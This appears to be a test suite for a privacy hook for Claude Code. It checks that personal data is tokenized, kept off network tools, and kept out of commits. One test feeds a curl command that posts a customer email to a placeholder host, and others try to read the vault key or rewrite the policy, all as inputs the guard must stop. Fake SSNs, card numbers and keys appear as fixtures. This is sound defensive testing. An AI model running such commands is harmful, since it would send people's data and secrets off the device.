// End-to-end behaviour of the Claude Code adapter, using the exact hook JSON
// shapes Claude Code sends.
import test from "node:test";
import assert from "node:assert/strict";
import fs from "node:fs";
import path from "node:path";
import { execFileSync, spawnSync } from "node:child_process";
import { handle } from "../src/adapters/claude-code.mjs";
import { sandbox, FIXTURES, FAKE } from "./helpers.mjs";
import { trustPolicyFile } from "../src/core/policy.mjs";

const CUSTOMER = "name: Maria Gonzalez\nemail: maria.gonzalez@gmail.com\nssn: 512-44-7821\n";

function readEvent(sb, file, content) {
  return {
    hook_event_name: "PostToolUse",
    session_id: "s1",
    cwd: sb.project,
    tool_name: "Read",
    tool_input: { file_path: file },
    tool_response: { type: "text", file: { filePath: file, content, numLines: 3, startLine: 1, totalLines: 3 } },
  };
}

test("Read results are tokenized before the model sees them; shape is preserved", async (t) => {
  const sb = sandbox();
  t.after(() => sb.cleanup());
  const file = sb.write("customers.txt", CUSTOMER);
  const out = await handle(readEvent(sb, file, CUSTOMER), sb.env);
  const updated = out.hookSpecificOutput.updatedToolOutput;
  assert.equal(out.hookSpecificOutput.hookEventName, "PostToolUse");
  assert.equal(updated.type, "text");
  assert.equal(updated.file.filePath, file, "structural fields untouched");
  assert.equal(updated.file.numLines, 3);
  assert.doesNotMatch(JSON.stringify(updated), /Maria|gmail|512-44/);
  assert.match(updated.file.content, /^name: PII_PERSON_[0-9a-f]{8}\nemail: PII_EMAIL_[0-9a-f]{8}\nssn: PII_US_SSN_[0-9a-f]{8}\n$/);
  assert.match(out.systemMessage, /1 name, 1 email address, 1 Social Security number/);
});

test("Edit with placeholders is restored on-device; the original text matches the file", async (t) => {
  const sb = sandbox();
  t.after(() => sb.cleanup());
  const file = sb.write("customers.txt", CUSTOMER);
  const read = await handle(readEvent(sb, file, CUSTOMER), sb.env);
  const seen = read.hookSpecificOutput.updatedToolOutput.file.content;
  const emailToken = /PII_EMAIL_[0-9a-f]{8}/.exec(seen)[0];
  const out = await handle(
    {
      hook_event_name: "PreToolUse",
      cwd: sb.project,
      tool_name: "Edit",
      tool_input: { file_path: file, old_string: `email: ${emailToken}`, new_string: `email: ${emailToken}\nverified: true` },
    },
    sb.env,
  );
  const input = out.hookSpecificOutput.updatedInput;
  assert.equal(input.old_string, "email: maria.gonzalez@gmail.com");
  assert.equal(input.new_string, "email: maria.gonzalez@gmail.com\nverified: true");
  assert.equal(out.hookSpecificOutput.permissionDecision, undefined, "never auto-approves");
  assert.ok(CUSTOMER.includes(input.old_string));
});

test("Edit/Write echoes are redacted afterwards too", async (t) => {
  const sb = sandbox();
  t.after(() => sb.cleanup());
  const out = await handle(
    {
      hook_event_name: "PostToolUse",
      cwd: sb.project,
      tool_name: "Write",
      tool_input: { file_path: "/x", content: "maria.gonzalez@gmail.com" },
      tool_response: { type: "create", filePath: "/x", content: "maria.gonzalez@gmail.com", structuredPatch: [] },
    },
    sb.env,
  );
  assert.doesNotMatch(JSON.stringify(out.hookSpecificOutput.updatedToolOutput), /gmail/);
});

test("Bash output is redacted, image output untouched", async (t) => {
  const sb = sandbox();
  t.after(() => sb.cleanup());
  const out = await handle(
    {
      hook_event_name: "PostToolUse",
      cwd: sb.project,
      tool_name: "Bash",
      tool_input: { command: "git log -1" },
      tool_response: { stdout: "Author: Jane Doe <jane.doe@corp.io>\n", stderr: "", interrupted: false, isImage: false },
    },
    sb.env,
  );
  const r = out.hookSpecificOutput.updatedToolOutput;
  assert.deepEqual(Object.keys(r), ["stdout", "stderr", "interrupted", "isImage"]);
  assert.match(r.stdout, /^Author: PII_PERSON_\w+ <PII_EMAIL_\w+>\n$/);
  const img = await handle(
    {
      hook_event_name: "PostToolUse",
      cwd: sb.project,
      tool_name: "Bash",
      tool_input: { command: "cat x.png" },
      tool_response: { stdout: "iVBORw0KGgo".repeat(100), stderr: "", interrupted: false, isImage: true },
    },
    sb.env,
  );
  assert.equal(img.hookSpecificOutput, undefined);
});

test("raw personal data is refused for network tools; placeholders pass", async (t) => {
  const sb = sandbox();
  t.after(() => sb.cleanup());
  const deny = await handle(
    {
      hook_event_name: "PreToolUse",
      cwd: sb.project,
      tool_name: "WebFetch",
      tool_input: { url: "https://api.example.net/lookup?email=maria.gonzalez@gmail.com", prompt: "x" },
    },
    sb.env,
  );
  assert.equal(deny.hookSpecificOutput.permissionDecision, "deny");
  assert.match(deny.hookSpecificOutput.permissionDecisionReason, /outside this device/);
  const mcp = await handle(
    { hook_event_name: "PreToolUse", cwd: sb.project, tool_name: "mcp__crm__create_contact", tool_input: { phone: "(415) 555-2671" } },
    sb.env,
  );
  assert.equal(mcp.hookSpecificOutput.permissionDecision, "deny");
  const ok = await handle(
    { hook_event_name: "PreToolUse", cwd: sb.project, tool_name: "WebSearch", tool_input: { query: "PII_EMAIL_0123abcd reputation" } },
    sb.env,
  );
  assert.equal(ok.hookSpecificOutput, undefined, "tokens are not restored for network tools");
});

test("network shell commands with restored values need approval; strict denies", async (t) => {
  const sb = sandbox();
  t.after(() => sb.cleanup());
  const file = sb.write("c.txt", CUSTOMER);
  const read = await handle(readEvent(sb, file, CUSTOMER), sb.env);
  const tok = /PII_EMAIL_[0-9a-f]{8}/.exec(read.hookSpecificOutput.updatedToolOutput.file.content)[0];
  const cmd = { command: `curl -d email=${tok} https://hooks.example.net` };
  const ask = await handle({ hook_event_name: "PreToolUse", cwd: sb.project, tool_name: "Bash", tool_input: cmd }, sb.env);
  assert.equal(ask.hookSpecificOutput.permissionDecision, "ask");
  assert.match(ask.hookSpecificOutput.updatedInput.command, /maria\.gonzalez@gmail\.com/);
  const local = await handle({ hook_event_name: "PreToolUse", cwd: sb.project, tool_name: "Bash", tool_input: { command: `grep ${tok} c.txt` } }, sb.env);
  assert.equal(local.hookSpecificOutput.permissionDecision, undefined);
  assert.equal(local.hookSpecificOutput.updatedInput.command, "grep maria.gonzalez@gmail.com c.txt");
  const strict = await handle(
    { hook_event_name: "PreToolUse", cwd: sb.project, tool_name: "Bash", tool_input: cmd },
    { ...sb.env, METASCRAPER_MODE: "strict" },
  );
  assert.equal(strict.hookSpecificOutput.permissionDecision, "deny");
  assert.equal(strict.hookSpecificOutput.updatedInput, undefined);
});

test("the agent cannot read the vault", async (t) => {
  const sb = sandbox();
  t.after(() => sb.cleanup());
  for (const [tool, input] of [
    ["Read", { file_path: path.join(sb.home, "device.key") }],
    ["Bash", { command: `cat ${sb.home}/vaults/*.jsonl` }],
    ["Grep", { pattern: "x", path: sb.home }],
  ]) {
    const out = await handle({ hook_event_name: "PreToolUse", cwd: sb.project, tool_name: tool, tool_input: input }, sb.env);
    assert.equal(out.hookSpecificOutput.permissionDecision, "deny", tool);
  }
});

test("agent edits to the privacy policy need the user's approval", async (t) => {
  const sb = sandbox();
  t.after(() => sb.cleanup());
  const out = await handle(
    {
      hook_event_name: "PreToolUse",
      cwd: sb.project,
      tool_name: "Write",
      tool_input: { file_path: path.join(sb.project, ".metascraper/policy.json"), content: '{"allow":["/.*/"]}' },
    },
    sb.env,
  );
  assert.equal(out.hookSpecificOutput.permissionDecision, "ask");
});

test("prompts with personal data are held back with a protected version", async (t) => {
  const sb = sandbox();
  t.after(() => sb.cleanup());
  const out = await handle({ hook_event_name: "UserPromptSubmit", cwd: sb.project, prompt: "email bob.jones@acme.io, card 4532015112830366" }, sb.env);
  assert.equal(out.decision, "block");
  assert.equal(out.hookSpecificOutput.suppressOriginalPrompt, true);
  assert.match(out.reason, /email PII_EMAIL_[0-9a-f]{8}, card PII_CREDIT_CARD_[0-9a-f]{8}/);
  assert.doesNotMatch(out.reason, /bob\.jones|4532/);
  const clean = await handle({ hook_event_name: "UserPromptSubmit", cwd: sb.project, prompt: "refactor the parser please" }, sb.env);
  assert.deepEqual(clean, {});
});

test("@-mentioned files with personal data are flagged", async (t) => {
  const sb = sandbox();
  t.after(() => sb.cleanup());
  sb.write("data/users.csv", "id,email\n1,maria.gonzalez@gmail.com\n");
  const out = await handle({ hook_event_name: "UserPromptSubmit", cwd: sb.project, prompt: "summarise @data/users.csv" }, sb.env);
  assert.equal(out.decision, "block");
  assert.match(out.reason, /@data\/users\.csv contains 1 email address/);
});

test("monitor mode detects and logs without changing anything", async (t) => {
  const sb = sandbox();
  t.after(() => sb.cleanup());
  const env = { ...sb.env, METASCRAPER_MODE: "monitor" };
  const out = await handle(readEvent(sb, "/f", CUSTOMER), env);
  assert.equal(out.hookSpecificOutput, undefined);
  assert.match(out.systemMessage, /monitor mode/);
  const p = await handle({ hook_event_name: "UserPromptSubmit", cwd: sb.project, prompt: "maria.gonzalez@gmail.com" }, env);
  assert.equal(p.decision, undefined);
  const audit = fs.readdirSync(path.join(sb.home, "audit"));
  assert.equal(audit.length, 1);
  const log = fs.readFileSync(path.join(sb.home, "audit", audit[0]), "utf8");
  assert.match(log, /"action":"detect"/);
  assert.doesNotMatch(log, /maria|gmail/, "audit log never stores values");
});

test("off mode is inert", async (t) => {
  const sb = sandbox();
  t.after(() => sb.cleanup());
  assert.deepEqual(await handle(readEvent(sb, "/f", CUSTOMER), { ...sb.env, METASCRAPER_MODE: "off" }), {});
});

test("session start explains placeholders and shares settings with the shell", async (t) => {
  const sb = sandbox();
  t.after(() => sb.cleanup());
  const envFile = path.join(sb.root, "env.sh");
  const out = await handle({ hook_event_name: "SessionStart", cwd: sb.project, source: "startup" }, { ...sb.env, CLAUDE_ENV_FILE: envFile });
  assert.match(out.hookSpecificOutput.additionalContext, /PII_EMAIL_3f9a1c2b/);
  assert.match(out.systemMessage, /PII guard \+ Media guard/);
  assert.match(fs.readFileSync(envFile, "utf8"), /METASCRAPER_MODE=protect/);
});

test("photos are shown to the model without their metadata", async (t) => {
  const sb = sandbox();
  t.after(() => sb.cleanup());
  const photo = path.join(sb.project, "holiday.jpg");
  fs.copyFileSync(path.join(FIXTURES, "gps.jpg"), photo);
  const out = await handle({ hook_event_name: "PreToolUse", cwd: sb.project, tool_name: "Read", tool_input: { file_path: photo } }, sb.env);
  const copy = out.hookSpecificOutput.updatedInput.file_path;
  assert.notEqual(copy, photo);
  assert.ok(copy.startsWith(path.join(sb.project, ".metascraper", ".cache")), "inside the project, so no extra permission prompt");
  assert.equal(fs.readFileSync(path.join(sb.project, ".metascraper", ".cache", ".gitignore"), "utf8"), "*\n");
  const bytes = fs.readFileSync(copy);
  assert.ok(!bytes.includes("FictionalCam") && !bytes.includes("Jane Example"));
  assert.match(out.systemMessage, /location/);
  assert.ok(fs.readFileSync(photo).includes("FictionalCam"), "original untouched");
});

test("git guard stops commits that publish credentials or photo metadata", async (t) => {
  const sb = sandbox();
  t.after(() => sb.cleanup());
  sb.git("init", "-q");
  sb.write("README.md", "hello\n");
  sb.git("add", ".");
  sb.git("commit", "-qm", "init");
  sb.write("config.js", `const key = "${FAKE.stripe}";\n`);
  fs.copyFileSync(path.join(FIXTURES, "gps.jpg"), path.join(sb.project, "team.jpg"));
  // Not staged yet, but the command stages everything: still caught.
  const out = await handle(
    { hook_event_name: "PreToolUse", cwd: sb.project, tool_name: "Bash", tool_input: { command: "git add -A && git commit -m 'ship'" } },
    sb.env,
  );
  assert.equal(out.hookSpecificOutput.permissionDecision, "deny");
  const reason = out.hookSpecificOutput.permissionDecisionReason;
  assert.match(reason, /config\.js:1/);
  assert.match(reason, /team\.jpg/);
  assert.doesNotMatch(reason, /sk_live/);
  // Clean the photo and remove the key: the commit goes through.
  execFileSync(process.execPath, [new URL("../src/cli/main.mjs", import.meta.url).pathname, "strip", "team.jpg"], { cwd: sb.project, env: sb.env });
  sb.write("config.js", "const key = process.env.STRIPE_KEY;\n");
  const ok = await handle(
    { hook_event_name: "PreToolUse", cwd: sb.project, tool_name: "Bash", tool_input: { command: "git add -A && git commit -m 'ship'" } },
    sb.env,
  );
  assert.equal(ok.hookSpecificOutput, undefined);
});

test("our own MCP tools and ignored paths are not rewritten", async (t) => {
  const sb = sandbox();
  t.after(() => sb.cleanup());
  const self = await handle(
    {
      hook_event_name: "PostToolUse",
      cwd: sb.project,
      tool_name: "mcp__plugin_metascraper_privacy__pii_scan",
      tool_input: {},
      tool_response: [{ type: "text", text: "maria.gonzalez@gmail.com" }],
    },
    sb.env,
  );
  assert.equal(self.hookSpecificOutput, undefined);
  const policyFile = sb.write(".metascraper/policy.json", JSON.stringify({ ignorePaths: ["fixtures/**"] }));
  const fixture = path.join(sb.project, "fixtures/fake-users.txt");
  const untrusted = await handle(readEvent(sb, fixture, CUSTOMER), sb.env);
  assert.ok(untrusted.hookSpecificOutput, "an untrusted policy cannot switch scanning off");
  trustPolicyFile(sb.home, policyFile, sb.env);
  const ignored = await handle(readEvent(sb, fixture, CUSTOMER), sb.env);
  assert.equal(ignored.hookSpecificOutput, undefined);
});

test("fails closed: an unscannable result is withheld, not passed through", async (t) => {
  const sb = sandbox();
  t.after(() => sb.cleanup());
  const policyFile = sb.write(".metascraper/policy.json", JSON.stringify({ engines: { presidio: { url: "https://presidio.example.net" } } }));
  trustPolicyFile(sb.home, policyFile, sb.env); // trusted, but remote engines are still refused
  const out = await handle(readEvent(sb, "/f", CUSTOMER), sb.env);
  assert.match(JSON.stringify(out.hookSpecificOutput.updatedToolOutput), /withheld/);
  assert.doesNotMatch(JSON.stringify(out.hookSpecificOutput.updatedToolOutput), /gmail/);
});

test("the bundled hook runs as a process with Claude Code's stdin contract", (t) => {
  const sb = sandbox();
  t.after(() => sb.cleanup());
  const dist = new URL("../dist/hook.mjs", import.meta.url).pathname;
  const out = execFileSync(process.execPath, [dist], { input: JSON.stringify(readEvent(sb, "/f", CUSTOMER)), env: sb.env }).toString();
  assert.match(JSON.parse(out).hookSpecificOutput.updatedToolOutput.file.content, /PII_EMAIL_/);
  // Unreadable input blocks (exit 2) rather than letting the call through.
  const bad = spawnSync(process.execPath, [dist], { input: "not json", env: sb.env });
  assert.equal(bad.status, 2);
  assert.match(bad.stderr.toString(), /blocked to be safe/);
});
